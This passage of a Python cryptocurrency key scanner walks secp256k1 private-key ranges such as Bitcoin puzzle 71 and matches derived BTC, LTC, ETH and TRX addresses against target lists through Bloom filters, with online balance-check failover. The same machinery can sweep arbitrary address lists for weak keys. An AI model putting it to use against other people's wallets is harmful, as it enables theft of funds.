            if rec != last:
                buf += rec
                last = rec
                n += 1
                if len(buf) >= (1 << 20):
                    out.write(buf)
                    buf.clear()
        out.write(buf)
    os.replace(tmp, out_path)
    for p in runs:
        os.remove(p)
    return n


def build_sorted_file(src: str, out_path: str, decode, tag: str):
    """External merge sort: addresses -> sorted unique 20-byte records, with little RAM."""
    st = {"total": 0, "skipped": 0, "invalid": 0, "examples": []}
    runs, buf = [], []
    tmpdir = os.path.join(TARGET_CACHE_DIR, "tmp")
    os.makedirs(tmpdir, exist_ok=True)

    def flush():
        buf.sort()
        path = os.path.join(tmpdir, f"{tag}_{len(runs)}.run")
        with open(path, "wb") as f:
            f.write(b"".join(buf))
        runs.append(path)
        buf.clear()

    for addr in iter_addresses(src):
        st["total"] += 1
        try:
            h = decode(addr)
        except Exception:
            st["invalid"] += 1
            if len(st["examples"]) < 3:
                st["examples"].append(addr[:60])
            continue
        if h is None:
            st["skipped"] += 1
            continue
        buf.append(h)
        if len(buf) >= SORT_CHUNK:
            flush()
            print(f"    {tag}: {st['total']:,} addresses read ...", flush=True)
    if buf:
        flush()
    st["unique"] = _merge_unique(runs, out_path) if runs else 0
    if not runs:
        open(out_path, "wb").close()
    return st


def build_bloom(paths, out_path: str) -> None:
    total = sum(os.path.getsize(p) // REC for p in paths)
    nbytes = max(128, (total * BLOOM_BITS_PER_ITEM + 7) // 8)
    m = nbytes * 8
    bits = bytearray(nbytes)
    for p in paths:
        for rec in _read_records(p):
            a = int.from_bytes(rec[:8], "big") % m
            bits[a >> 3] |= 1 << (a & 7)
            b = int.from_bytes(rec[8:16], "big") % m
            bits[b >> 3] |= 1 << (b & 7)
    tmp = out_path + ".tmp"
    with open(tmp, "wb") as f:
        f.write(bits)
    os.replace(tmp, out_path)


def _file_sig(path: str) -> str:
    st = os.stat(path)
    return f"{st.st_size}:{st.st_mtime_ns}"


def _load_meta() -> dict:
    try:
        with open(os.path.join(TARGET_CACHE_DIR, "meta.json"), encoding="utf-8") as f:
            meta = json.load(f)
        if meta.get("version") == CACHE_VERSION:
            return meta
    except (OSError, ValueError):
        pass
    return {"version": CACHE_VERSION, "coins": {}, "blooms": {}}


def _save_meta(meta: dict) -> None:
    with open(os.path.join(TARGET_CACHE_DIR, "meta.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f)


def load_prefix_structures(path: str, version: int, p2sh):
    """Old prefix filter (RAM heavy): only used when PREFIX_MATCH = True and few addresses."""
    dec = _p2pkh_decoder("BTC", version, p2sh)
    prefix_map, count = {}, 0
    for addr in iter_addresses(path):
        try:
            if dec(addr) is None:
                continue
        except Exception:
            continue
        count += 1
        if count > PREFIX_MAX_TARGETS:
            print(f"Note: more than {PREFIX_MAX_TARGETS:,} BTC addresses - prefix matching disabled "
                  f"(it needs too much RAM).")
            return None
        prefix_map.setdefault(addr[:PREFIX_LEN], []).append(addr)
    intervals = []
    for p in prefix_map:
        intervals.extend(prefix_intervals(p))
    merged = merge_intervals(intervals)
    return prefix_map, [m[0] for m in merged], [m[1] for m in merged]


def load_targets(required: bool = True):
    """Builds (or reuses) the compact target files and returns small descriptors for the workers."""
    os.makedirs(TARGET_CACHE_DIR, exist_ok=True)
    meta = _load_meta()

    coins = []          # (domain, name, version, source file, decoder)
    for name, path, version, p2sh in P2PKH_COINS:
        if name == "BTC" or EXTRA_COINS_ENABLED:
            if name == "BTC":
                dec = _btc_p2pkh_decode
            elif name == "LTC":
                dec = _ltc_p2pkh_decode
            else:
                dec = _p2pkh_decoder(name, version, p2sh)
            coins.append(("p2", name, version, path, dec))
    if ETH_ENABLED:
        coins.append(("ke", "ETH", None, ETH_ADDRESS_FILE, _eth_decode))
    if EXTRA_COINS_ENABLED:
        coins.append(("ke", "TRX", 0x41, TRX_ADDRESS_FILE, _trx_decode))
        # Litecoin's 3rd address type, nested-segwit (M..., P2SH): a different hash than the
        # legacy/native-segwit addresses above, so it gets its own domain ("p3").
        coins.append(("p3", "LTC_SH", 0x32, LTC_ADDRESS_FILE, _ltc_p2sh_decode))
        # BTC's P2SH-P2WPKH (3...) targets, FROM adress.txt - the per-key P2SH hash (domain
        # "p3") is the SAME value for every coin in that domain (it only depends on the
        # compressed pubkey), so this rides along on the one hash160 call the line above
        # already pays for: zero EXTRA per-key cost. That's also exactly why it's gated the
        # same way as LTC_SH instead of being unconditional like legacy/bc1 BTC above - with
        # EXTRA_COINS_ENABLED off, nothing here is computed in the first place, so turning
        # BTC_SH on by itself would add a new hash160 call per key, which isn't free.
        coins.append(("p3", "BTC_SH", 0x05, "adress.txt", _btc_p2sh_decode))

    built, missing = {}, []
    for domain, name, version, src, dec in coins:
        if not os.path.exists(src):
            missing.append(src)
            continue
        out = os.path.join(TARGET_CACHE_DIR, f"{name}.bin")
        sig = _file_sig(src)
        info = meta["coins"].get(name)
        if not (info and info.get("sig") == sig and info.get("src") == src and os.path.exists(out)):
            print(f"Building the target cache for {name} from {src} (only needed once) ...",
                  flush=True)
            info = build_sorted_file(src, out, dec, name)
            info.update(sig=sig, src=src)
            meta["coins"][name] = info
            _save_meta(meta)
        built[name] = (domain, version, out, info)

    targets = {"p2": None, "ke": None, "p3": None, "prefix": None}
    for domain in ("p2", "ke", "p3"):
        members = [(name, v, path, info["unique"]) for name, (d, v, path, info) in built.items()
                   if d == domain and info["unique"] > 0]
        if not members:
            continue
        bloom = os.path.join(TARGET_CACHE_DIR, f"{domain}.bloom")
        key = "|".join(f"{n}:{built[n][3]['sig']}" for n, _v, _p, _c in members) \
              + f"|{BLOOM_BITS_PER_ITEM}"
        if meta["blooms"].get(domain) != key or not os.path.exists(bloom):
            print(f"Building the Bloom filter ({domain}) ...", flush=True)
            build_bloom([p for _n, _v, p, _c in members], bloom)
            meta["blooms"][domain] = key
            _save_meta(meta)
        targets[domain] = {"bloom": bloom, "coins": members}

    if all(targets[d] is None for d in ("p2", "ke")):
        if not required:
            return targets
        sys.exit("No usable target addresses found (checked: "
                 + ", ".join(dict.fromkeys(c[3] for c in coins)) + ").")

    counts = [f"{n} {info['unique']:,}" for n, (_d, _v, _p, info) in built.items()]
    print("Targets loaded: " + " | ".join(counts))
    for n, (_d, _v, _p, info) in built.items():
        if info["skipped"] or info["invalid"]:
            ex = (" (e.g. " + ", ".join(info["examples"]) + ")") if info["examples"] else ""
            print(f"  Note {n}: {info['skipped']:,} script/other-type and {info['invalid']:,} "
                  f"invalid or unsupported lines skipped{ex}")
    if missing:
        print("Note: not found, skipped: " + ", ".join(dict.fromkeys(missing)))

    if PREFIX_MATCH and "BTC" in built:
        _n, path, version, p2sh = P2PKH_COINS[0]
        targets["prefix"] = load_prefix_structures(path, version, p2sh)
    return targets


def normalize_digits(s: str) -> str:
    """Convert Persian/Arabic digits, percent signs, and decimal separators to standard ASCII."""
    persian = '۰۱۲۳۴۵۶۷۸۹'
    arabic = '٠١٢٣٤٥٦٧٨٩'
    for i in range(10):
        s = s.replace(persian[i], str(i)).replace(arabic[i], str(i))
    s = s.replace('٪', '%').replace('٫', '.').replace('/', '.')
    return s.strip()


def parse_range(line: str, default_puzzle: int = 71):
    """Enhanced range parser supporting:
      - Puzzle numbers: '71'
      - Hex ranges: '400000:7FFFFF' or '0x400000-0x7FFFFF'
      - Puzzle with percentage slice: '71: 20% - 30%', '71: 20%-25%', '71: 20% to 30%'
      - Puzzle with single percent: '71: 50%', '71@50%', '71, 50%', '71 50%'
      - Standalone percentage slice: '20% - 30%', '20%-25%' (defaults to puzzle 71)
      - Standalone single percent: '50%', '49.9%' (defaults to puzzle 71)
      - Hex range with percent: '0x400000:0x7FFFFF: 20%-30%'
      - Persian/Arabic numerals supported
    """
    global CENTER_PERCENT
    raw = normalize_digits(line)

    # 1. Hex range with percent slice: A:B:pct1-pct2 or A:B @ pct1-pct2
    m_hex_pct = re.match(r'^(0x[0-9a-fA-F]+|[0-9a-fA-F]{6,})\s*:\s*(0x[0-9a-fA-F]+|[0-9a-fA-F]{6,})\s*[:,\s@]+\s*([0-9.]+)\s*%?\s*(?:-|:|to|\.\.)\s*([0-9.]+)\s*%?$', raw, re.IGNORECASE)
    if m_hex_pct:
        base_start = int(m_hex_pct.group(1), 16)
        base_end = int(m_hex_pct.group(2), 16)
        p1, p2 = float(m_hex_pct.group(3)), float(m_hex_pct.group(4))
        if 0 < p1 <= 1.0 and 0 < p2 <= 1.0: p1, p2 = p1 * 100, p2 * 100
        if p1 > p2: p1, p2 = p2, p1
        span = base_end - base_start + 1
        s = base_start + int(span * (p1 / 100.0))
        e = base_start + int(span * (p2 / 100.0)) - 1
        return max(1, s), min(SECP256K1_N - 1, max(s, e))

    # 2. Puzzle with percentage range: '71: 20% - 30%', '71: 20%-25%', '71: 20% to 30%', '71, 20%-30%'
    m_puz_pct_range = re.match(r'^(\d+)\s*[:,\s@]+\s*([0-9.]+)\s*%?\s*(?:-|:|to|\.\.)\s*([0-9.]+)\s*%?$', raw, re.IGNORECASE)
    if m_puz_pct_range:
        puz = int(m_puz_pct_range.group(1))
        p1 = float(m_puz_pct_range.group(2))
        p2 = float(m_puz_pct_range.group(3))
        if not 1 <= puz <= 256:
            raise ValueError(f'puzzle number {puz} must be between 1 and 256')
        if 0 < p1 <= 1.0 and 0 < p2 <= 1.0: p1, p2 = p1 * 100, p2 * 100
        if p1 > p2: p1, p2 = p2, p1
        CENTER_PERCENT = 50.0  # Center subslice symmetrically
        p_start = 1 << (puz - 1)
        p_end = (1 << puz) - 1
        span = p_end - p_start + 1
        s = p_start + int(span * (p1 / 100.0))
        e = p_start + int(span * (p2 / 100.0)) - 1
        return max(p_start, s), min(p_end, max(s, e))

    # 3. Puzzle with single percentage: '71: 50%', '71@49.9%', '71@25', '71, 50%', '71 50%', '71, 25'
    m_puz_pct_single = re.match(r'^(\d+)\s*([@]|[:,\s])\s*([0-9.]+)\s*(%?)$', raw)
    if m_puz_pct_single:
        puz = int(m_puz_pct_single.group(1))
        sep = m_puz_pct_single.group(2)
        pct = float(m_puz_pct_single.group(3))
        has_pct = bool(m_puz_pct_single.group(4))
        if 1 <= puz <= 256 and (has_pct or sep == '@' or (sep in (',', ' ') and pct <= 100)):
            if 0 < pct <= 1.0: pct *= 100
            CENTER_PERCENT = pct
            p_start = 1 << (puz - 1)
            p_end = (1 << puz) - 1
            return p_start, p_end

    # 4. Standalone percentage range: '20% - 30%', '20%-25%', '20% to 30%'
    m_standalone_pct_range = re.match(r'^([0-9.]+)\s*%?\s*(?:-|:|to|\.\.)\s*([0-9.]+)\s*%$', raw, re.IGNORECASE)
    if m_standalone_pct_range:
        p1 = float(m_standalone_pct_range.group(1))
        p2 = float(m_standalone_pct_range.group(2))
        puz = default_puzzle
        if 0 < p1 <= 1.0 and 0 < p2 <= 1.0: p1, p2 = p1 * 100, p2 * 100
        if p1 > p2: p1, p2 = p2, p1
        CENTER_PERCENT = 50.0  # Center subslice symmetrically
        p_start = 1 << (puz - 1)
        p_end = (1 << puz) - 1
        span = p_end - p_start + 1
        s = p_start + int(span * (p1 / 100.0))
        e = p_start + int(span * (p2 / 100.0)) - 1
        return max(p_start, s), min(p_end, max(s, e))

    # 5. Standalone single percent: '50%', '49.9%'
    m_standalone_pct_single = re.match(r'^([0-9.]+)\s*%$', raw)
    if m_standalone_pct_single:
        pct = float(m_standalone_pct_single.group(1))
        if 0 < pct <= 1.0: pct *= 100
        CENTER_PERCENT = pct
        puz = default_puzzle
        p_start = 1 << (puz - 1)
        p_end = (1 << puz) - 1
        return p_start, p_end

    # 6. Standard puzzle number only: '71'
    if raw.isdigit():
        n = int(raw)
        if not 1 <= n <= 256:
            raise ValueError(f'puzzle number {n} must be between 1 and 256')
        return 1 << (n - 1), (1 << n) - 1

    # 7. Standard hex range: 'A:B' or 'A-B'
    sep = ':' if ':' in raw else ('-' if '-' in raw else None)
    if sep is not None:
        a, b = (x.strip() for x in raw.split(sep, 1))
        try:
            start, end = int(a, 16), int(b, 16)
            return (start, end) if start <= end else (end, start)
        except ValueError:
            pass

    raise ValueError(f'Could not parse range from "{line}"')


def _read_ranges(path: str, tag: str = ""):
    out = []
    for line in clean_lines(path):
        try:
            start, end = parse_range(line)
        except ValueError as e:
            sys.exit(f"Invalid line in {path}: '{line}' - {e}")
        if start < 1 or end >= SECP256K1_N:
            sys.exit(f"Invalid range in {path}: {line}")
        out.append((tag + line, start, end))
    return out


def load_ranges(verbose: bool = True):
    """Ranges of range.txt (scanned in order, window by window)"""
    if not os.path.exists(RANGE_FILE):
        if verbose:
            print(f"Note: {RANGE_FILE} not found.")
        return []
    ranges = _read_ranges(RANGE_FILE)
    if verbose:
        print(f"Ranges loaded: {len(ranges)} from {RANGE_FILE}")
    return ranges


def load_random_ranges(verbose: bool = True):
    """Ranges of range1.txt (searched randomly, without limit)"""
    if not os.path.exists(RANGE_FILE_2):
        return []
    rranges = _read_ranges(RANGE_FILE_2, "range1.txt: ")
    if verbose and rranges:
        print(f"Random-search ranges loaded: {len(rranges)} from {RANGE_FILE_2}")
    return rranges


# ---------- Progress ----------
def load_state():
    """A corrupted/unreadable state.json (bad JSON, wrong shape, truncated write from a crash
    or a manual edit) used to crash the whole program on startup with an unhandled exception.
    Now it just falls back to starting fresh (0, 0, 0) and tells the person why, instead of
    refusing to run at all. Also returns the LABEL of the range that was saved (the raw
    range.txt line, e.g. "71" or "400000:7fffffffffffffffff") - "" for an old-format file
    saved before this existed. See reconcile_state_with_ranges() for why this matters."""
    if not os.path.exists(STATE_FILE):
        return 0, 0, 0, ""
    try:
        with open(STATE_FILE) as f:
            s = json.load(f)
        if not isinstance(s, dict):
            raise ValueError("state.json does not contain a JSON object")
        if s.get("v") != STATE_VERSION:
            return 0, 0, 0, ""               # a different/older format: start fresh, not a crash
        idx, step, done = s.get("range_index", 0), s.get("step", 0), s.get("done", 0)
        label = s.get("range_label", "")
        layout = (s.get("center_percent"), s.get("pages_per_side"), s.get("page_size"))
        if layout[0] is not None and layout != (CENTER_PERCENT, PAGES_PER_SIDE, PAGE_SIZE) \
                and (step or done):
            print(f"Warning: the center percent / page settings changed since the last run "
                  f"({layout[0]}% -> {CENTER_PERCENT:g}%). The saved position would point at "
                  f"different keys, so range [{label}] restarts from its new center.",
                  flush=True)
            step, done = 0, 0
        if not all(isinstance(x, int) and not isinstance(x, bool) for x in (idx, step, done)):
            raise ValueError("range_index/step/done must be integers")
        if not isinstance(label, str):
            raise ValueError("range_label must be a string")
        if idx < 0 or step < 0 or done < 0:
            raise ValueError("range_index/step/done can't be negative")
        return idx, step, done, label
    except Exception as e:
        print(f"Warning: {STATE_FILE} is corrupted or unreadable ({e}) - starting fresh "
              f"from the beginning of range.txt instead of crashing.", flush=True)
        return 0, 0, 0, ""


def save_state(idx: int, step: int, done: int, ranges) -> None:
    label = ranges[idx][0] if 0 <= idx < len(ranges) else ""
    tmp = STATE_FILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump({"v": STATE_VERSION, "range_index": idx, "step": step, "done": done,
                  "range_label": label, "center_percent": CENTER_PERCENT,
                  "pages_per_side": PAGES_PER_SIDE, "page_size": PAGE_SIZE}, f)
    os.replace(tmp, STATE_FILE)


def reconcile_state_with_ranges(idx: int, step: int, done: int, saved_label: str, ranges):
    """range_index is just a position in range.txt - if that file is edited (lines reordered,
    added, or removed) between runs, the saved index can silently point at a completely
    different range than the one actually in progress, and the program would resume scanning
    the WRONG range with no warning at all. This cross-checks the saved range's LABEL (the
    raw range.txt line) against what's actually at that index now: if it still matches,
    nothing changes; if the same label moved to a different line, the index is corrected to
    follow it (step/done carry over, since it's the same range); if the label is gone from
    the file entirely, or there's no saved label (older state.json), falls back to position-
    only resume as before - with a clear warning in the first case, since that one means real
    progress has become ambiguous. If range.txt has the same line repeated more than once,
    matching by label can't tell those occurrences apart - but since the label IS the exact
    range.txt line, identical labels always parse to the identical (start, end) too, so which
    occurrence is picked doesn't matter: they're the same range either way."""
    if not ranges:
        return idx, step, done
    if not saved_label:
        return idx, step, done                      # nothing to check against (old save format)
    if 0 <= idx < len(ranges) and ranges[idx][0] == saved_label:
        return idx, step, done                       # still exactly where we left it
    for i, (label, _s, _e) in enumerate(ranges):
        if label == saved_label:
            if i != idx:
                print(f"Note: range.txt changed - range [{saved_label}] moved from position "
                      f"{idx} to {i} in the file. Resuming it there, same progress.", flush=True)
            return i, step, done
    print(f"Warning: the range [{saved_label}] that was in progress is no longer in "
          f"{RANGE_FILE} - it may have been edited. Starting from the beginning of the "
          f"current {RANGE_FILE} instead of guessing.", flush=True)
    return 0, 0, 0


# ---------- Pages (streamed, no huge lists) ----------
def center_point(start: int, end: int) -> int:
    """CENTER_PERCENT of the range, as exact integer arithmetic (no float rounding drift):
    CENTER_PERCENT is scaled to thousandths (49.9 -> 499/1000) once here, so changing that
    ONE module-level number is enough - nothing else needs editing."""
    pct_num = round(CENTER_PERCENT * 1000)      # 49.9 -> 49900 (thousandths of a percent)
    pct_den = 100_000
    return start + (end - start + 1) * pct_num // pct_den


def step_layout(start: int, end: int, step: int):
    """Number of pages above and below the center for one step, plus the start index"""
    C = center_point(start, end)
    i0 = step * PAGES_PER_SIDE
    i_max = (step + 1) * PAGES_PER_SIDE - 1
    up_count = max(0, min(i_max, (end - C) // PAGE_SIZE) - i0 + 1)
    down_count = max(0, min(i_max, (C - 1 - start) // PAGE_SIZE) - i0 + 1)
    return C, i0, up_count, down_count


def up_pages(start, end, C, i0, count):
    for i in range(i0, i0 + count):
        first = C + i * PAGE_SIZE
        yield (first, min(first + PAGE_SIZE - 1, end))


def down_pages(start, end, C, i0, count):
    for i in range(i0, i0 + count):
        last = C - i * PAGE_SIZE - 1
        yield (max(last - PAGE_SIZE + 1, start), last)


def interleaved_pages(start, end, C, i0, up_count, down_count):
    """Pages alternate: up, down, up, down ..."""
    for pair in zip_longest(up_pages(start, end, C, i0, up_count),
                            down_pages(start, end, C, i0, down_count)):
        for p in pair:
            if p is not None:
                yield p


def next_state_after(ranges, idx, step):
    start, end = ranges[idx][1], ranges[idx][2]
    _, _, u2, d2 = step_layout(start, end, step + 1)
    finished = (MAX_STEPS_PER_RANGE and step + 1 >= MAX_STEPS_PER_RANGE) or (u2 + d2 == 0)
    return (idx + 1, 0) if finished else (idx, step + 1)


def worker_count() -> int:
    """WORKERS if set, otherwise all CPU cores minus one (so the computer stays usable)."""
    if WORKERS:
        return WORKERS
    return max(1, (os.cpu_count() or 1) - 1)


def fmt_duration(sec: float) -> str:
    years = sec / 31557600
    if sec < 60:
        return f"{sec:.0f} sec"
    if sec < 3600:
        return f"{sec / 60:.0f} min"
    if sec < 86400:
        return f"{sec / 3600:.1f} hours"
    if years < 1:
        return f"{sec / 86400:.1f} days"
    return f"{years:.3g} years"


# ---------- Workers ----------
_P2 = _KE = _PFX = _P3 = None
_SHOW_ALL = False


def _open_mm(path: str):
    with open(path, "rb") as f:
        return mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ)


def _open_domain(d):
    if not d:
        return None
    bloom = _open_mm(d["bloom"])
    return (bloom, len(bloom) * 8,
            [(name, version, _open_mm(path), n) for name, version, path, n in d["coins"]])


def _init_worker(targets, show_all):
    global _P2, _KE, _PFX, _P3, _SHOW_ALL
    if mp.current_process().name != "MainProcess":
        signal.signal(signal.SIGINT, signal.SIG_IGN)     # only the main process handles Ctrl+C
    _SHOW_ALL = show_all
    _P2 = _open_domain(targets.get("p2"))
    _KE = _open_domain(targets.get("ke"))
    _P3 = _open_domain(targets.get("p3"))
    _PFX = targets.get("prefix")


def _bloom_has(mm, m: int, h: bytes) -> bool:
    a = int.from_bytes(h[:8], "big") % m
    if not (mm[a >> 3] >> (a & 7)) & 1:
        return False
    b = int.from_bytes(h[8:16], "big") % m
    return (mm[b >> 3] >> (b & 7)) & 1 == 1


def _bin_has(mm, n: int, h: bytes) -> bool:
    lo, hi = 0, n
    while lo < hi:
        mid = (lo + hi) >> 1
        if mm[mid * REC:(mid + 1) * REC] < h:
            lo = mid + 1
        else:
            hi = mid
    return lo < n and mm[lo * REC:(lo + 1) * REC] == h


def coin_address(name: str, version, h) -> str:
    """Rebuild the address text from the 20-byte hash (nothing but hashes is stored).
    h accepts bytes, bytearray, or a hex string (with or without a 0x prefix); anything
    else raises ValueError instead of silently producing a wrong address."""
    if isinstance(h, str):
        s = h.strip()
        if s[:2].lower() == "0x":
            s = s[2:]
        h = bytes.fromhex(s)          # raises ValueError on odd length / non-hex chars
    elif isinstance(h, bytearray):
        h = bytes(h)
    if not isinstance(h, bytes):
        raise ValueError(f"coin_address: hash must be bytes or hex, got {type(h).__name__}")
    if name == "ETH":
        return to_checksum_address("0x" + h.hex())
    if name == "BCH":
        return f"{cashaddr_encode(h)} (legacy {b58check_encode(0, h)})"
    return b58check_encode(version, h)


def ltc_p2sh_hash(compressed_pubkey_hash160: bytes) -> bytes:
    """Nested-segwit (P2SH-P2WPKH) hash: hash160 of the P2WPKH witness script
    0x00 0x14 <hash160>. Despite the name (kept for history), this is coin-agnostic - it's
    the same formula behind LTC's M... addresses AND BTC's 3... addresses (domain "p3")."""
    return hash160(b"\x00\x14" + compressed_pubkey_hash160)


def scan_page(item):
    label, first, last = item
    hits = []
    p2, ke, pfx, p3 = _P2, _KE, _PFX, _P3
    want_unc = CHECK_BTC_UNCOMPRESSED or _SHOW_ALL
    want_he = ke is not None or _SHOW_ALL
    need_pu = want_unc or want_he
    for k in range(first, last + 1):
        pub = PublicKey.from_secret(k.to_bytes(32, "big"))
        pc = pub.format(compressed=True)
        pu = pub.format(compressed=False) if need_pu else None
        hc = hash160(pc)
        hu = hash160(pu) if want_unc else None
        he = eth_hash(pu) if want_he else None

        if _SHOW_ALL:
            print(f"{k:x} {h160_to_addr(hc)} {h160_to_addr(hu)} 0x{he.hex()}", flush=True)

        matched = False
        if ke is not None and _bloom_has(ke[0], ke[1], he):
            for name, version, mm, n in ke[2]:
                if _bin_has(mm, n, he):
                    hits.append(("EXACT", label, k, coin_address(name, version, he), "", name))
                    matched = True

        if p2 is not None:
            for atype, h in (("compressed", hc), ("uncompressed", hu)):
                if h is not None and _bloom_has(p2[0], p2[1], h):
                    for name, version, mm, n in p2[2]:
                        if _bin_has(mm, n, h):
                            hits.append(("EXACT", label, k, coin_address(name, version, h),
                                         "", f"{name} {atype}"))
                            matched = True

        if p3 is not None:                                 # nested-segwit: LTC (M...), BTC (3...)
            hsh = ltc_p2sh_hash(hc)
            if _bloom_has(p3[0], p3[1], hsh):
                for name, version, mm, n in p3[2]:
                    if _bin_has(mm, n, hsh):
                        hits.append(("EXACT", label, k, coin_address(name, version, hsh),
                                     "", f"{name} P2SH-segwit"))
                        matched = True

        if pfx is not None and not matched:                 # optional BTC prefix filter
            prefix_map, starts, ends = pfx
            for atype, h in (("compressed", hc), ("uncompressed", hu)):
                if h is None:
                    continue
                hv = int.from_bytes(h, "big")
                i = bisect_right(starts, hv) - 1
                if i >= 0 and hv <= ends[i]:
                    addr = h160_to_addr(h)
                    targets = prefix_map.get(addr[:PREFIX_LEN])
                    if targets:
                        hits.append(("PREFIX", label, k, addr, ",".join(targets), atype))
    return hits


# ---------- Online check ----------
ONLINE_STATS = {"checked": 0, "errors": 0, "hits": 0}


def fetch_address(addr: str, base: str = None):
    req = urllib.request.Request(
        (base or API_URL) + addr,
        headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
    )
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        return json.loads(resp.read().decode("utf-8"))


def _int(x) -> int:
    try:
        return int(x)
    except (TypeError, ValueError):
        return 0


def eth_balance_wei(addr: str) -> int:
    return int(evm_rpc_call(_eth_rpc_url(), "eth_getBalance", [addr, "latest"]), 16)


# BTC API chain (owner's failover chain): blockstream.info <-> mempool.space alternate as
# the two healthy primaries (max ~1 request/second per host - that is what prevents IP
# blocks), Guarda's Blockbook is the emergency 3rd API and trezor's Blockbook the final
# 4th one - every one of them key-free. 3... addresses are checked online AND offline.
BTC_APIS = [ESPLORA_BASES[0] + "address/", ESPLORA_BASES[1] + "address/",
            GUARDA_BTC_API, TREZOR_BTC_API]
# Healthy-request alternation counters (one per service): while a service is FULLY healthy
# (api_idx == 0), its consecutive requests rotate between its FIRST TWO APIs; in failover
# mode the rotated backup is used alone until the self-heal returns it to the primary.
_API_SEQ = {}
# Penalty box: an API (url, or fetcher identity) that just FAILED is skipped by the
# alternator for API_PENALTY_SECONDS, then tried again (self-healing). This covers the
# "half-broken second host" case that can never trigger the 2-in-a-row rotation.
_LAST_FAILED_API = {}
API_PENALTY_SECONDS = 60.0
# GLOBAL CIRCUIT BREAKER: when the WHOLE network is down (ISP outage, blackhole), every
# request would otherwise hang for ONLINE_TIMEOUT and freeze the online phases for minutes.
# After NET_BREAKER_THRESHOLD consecutive online failures, ALL online checking pauses for
# NET_BREAKER_PAUSE seconds (offline scanning continues at full speed); after the pause one
# request goes out as a probe - success resets the breaker, failure re-opens it instantly.
_NET_BREAKER = {"fails": 0, "open_until": 0.0}
NET_BREAKER_THRESHOLD = 6
NET_BREAKER_PAUSE = 60.0


def _net_open() -> bool:
    """True when online checking is allowed (offline mode off, breaker closed / pause elapsed)."""
    if not ONLINE_CHECK:
        return False                        # --no-online / --offline: never issue a request
    return time.time() >= _NET_BREAKER["open_until"]


def _disable_all_online() -> None:
    """--no-online / --offline: switch off EVERY per-coin online entry in ONE place, so not
    only the master flag (checked by _net_open / the low-level _online_* functions below) but
    also the per-coin samplers (_coin_on) skip instantly and never auto-resume (the cooldown
    self-heal in _coin_on only re-enables a coin when disabled_until > 0, which this never sets)."""
    for st in ONLINE_STATE.values():
        st["on"] = False
        st["disabled_until"] = 0.0


def _net_fail() -> None:
    b = _NET_BREAKER
    b["fails"] += 1
    if b["fails"] >= NET_BREAKER_THRESHOLD and time.time() >= b["open_until"]:
        b["open_until"] = time.time() + NET_BREAKER_PAUSE
        print(f"  [online] NETWORK BREAKER: {b['fails']} online failures in a row - "
              f"online checking pauses for {NET_BREAKER_PAUSE:.0f}s (offline scanning "
              f"continues at full speed, then one probe request re-tests the network).",
              flush=True)


def _net_ok() -> None:
    _NET_BREAKER["fails"] = 0


def _mark_api_fail(name: str, api) -> None:
    _LAST_FAILED_API[name] = (id(api) if callable(api) else api, time.time())


def _alternating(name: str, urls: list) -> str:
    """Anti-block request spreading: while service `name` is fully healthy, its consecutive
    requests alternate between its FIRST TWO APIs - each host then sees at most one request
    per second (the scan paces itself to 1 request/second per coin). A host that JUST failed
    sits in the penalty box for API_PENALTY_SECONDS (the other host takes over), then gets
    tried again automatically. In failover mode the rotated backup API is used alone until
    _service_ok's self-heal restores the primary."""
    seq = _API_SEQ.get(name)
    if seq is None:
        seq = _API_SEQ[name] = [0]
    pick = urls[seq[0] % 2]                   # first-ever pick = urls[0] (the PRIMARY)
    seq[0] += 1
    pen = _LAST_FAILED_API.get(name)
    if pen is not None and len(urls) >= 2 and (time.time() - pen[1]) < API_PENALTY_SECONDS:
        if (id(pick) if callable(pick) else pick) == pen[0]:
            pick = urls[seq[0] % 2]           # skip the penalized host for now
            seq[0] += 1
    return pick


ONLINE_STATE = {name: {"on": True, "fail": 0, "api_idx": 0, "disabled_until": 0.0,
                       "last_check": 0.0}
                for name in ("btc", "eth", "bch", "dash", "doge", "ltc", "ltc_bech32", "trx",
                             "bnb", "matic", "avax", "ftm", "arb", "op")}
# "ltc" and "ltc_bech32" used to share ONE state/throttle key: since LTC always comes before
# LTC_BECH32 in ONLINE_SCHEDULE, LTC always "won" that shared slot first on every cycle, so
# LTC_BECH32 was throttled 100% of the time and never actually ran a single real check. Each
# now gets its own independent key/throttle - same idea, just not starved.
EXTRA_COIN_KEYS = {"bch", "dash", "doge", "ltc", "ltc_bech32"}


def _service_ok(name: str) -> None:
    ONLINE_STATE[name]["fail"] = 0
    _net_ok()                               # a success proves the network is back
    # SELF-HEAL: a service running on a BACKUP api goes back to its PRIMARY after 25
    # healthy checks, so a long transient outage never permanently strands the scan on
    # a slower backup. If the primary is still broken, the very next error rotates away
    # again immediately (403/429/430) or after 2 consecutive errors (timeouts etc.).
    st = ONLINE_STATE[name]
    if st["api_idx"] > 0:
        st["ok_streak"] = st.get("ok_streak", 0) + 1
        if st["ok_streak"] >= 25:
            st["api_idx"] = 0
            st["ok_streak"] = 0
            print(f"  [online] {name.upper()} healthy on the backup for a while - "
                  f"testing the primary API again.", flush=True)
    else:
        st["ok_streak"] = 0


def _api_count(name: str) -> int:
    """How many APIs a service can rotate through: BTC 3 (Guarda, blockstream, mempool.space);
    ETH 4 (publicnode + 3 backups); every EVM chain its primary + backups; BCH/DASH/DOGE/LTC
    via OTHER_COIN_FETCHERS; TRX 2 (TronGrid + TronScan backup)."""
    if name == "btc":
        return len(BTC_APIS)
    if name == "eth":
        return 1 + len(ETH_RPC_URL_BACKUPS)
    if name == "trx":
        return 1 + len(TRON_BACKUP_APIS)
    chain = name.upper()
    if chain in EVM_EXTRA_CHAINS:
        return 1 + len(EVM_BACKUP_RPC.get(chain, []))
    coin = "LTC" if name == "ltc_bech32" else chain
    return len(OTHER_COIN_FETCHERS[coin]) if coin in OTHER_COIN_FETCHERS else 1


def _eth_rpc_url() -> str:
    """Current ETH JSON-RPC endpoint: healthy = alternate publicnode <-> drpc (1 req/s each);
    failover = the rotated backup written by _service_fail."""
    idx = ONLINE_STATE["eth"]["api_idx"]
    if idx == 0 and ONLINE_STATE["eth"]["on"] and ETH_RPC_URL_BACKUPS:
        return _alternating("eth", [ETH_RPC_URL, ETH_RPC_URL_BACKUPS[0]])
    if idx and ETH_RPC_URL_BACKUPS:
        return ETH_RPC_URL_BACKUPS[(idx - 1) % len(ETH_RPC_URL_BACKUPS)]
    return ETH_RPC_URL


def _evm_rpc_url(chain: str) -> str:
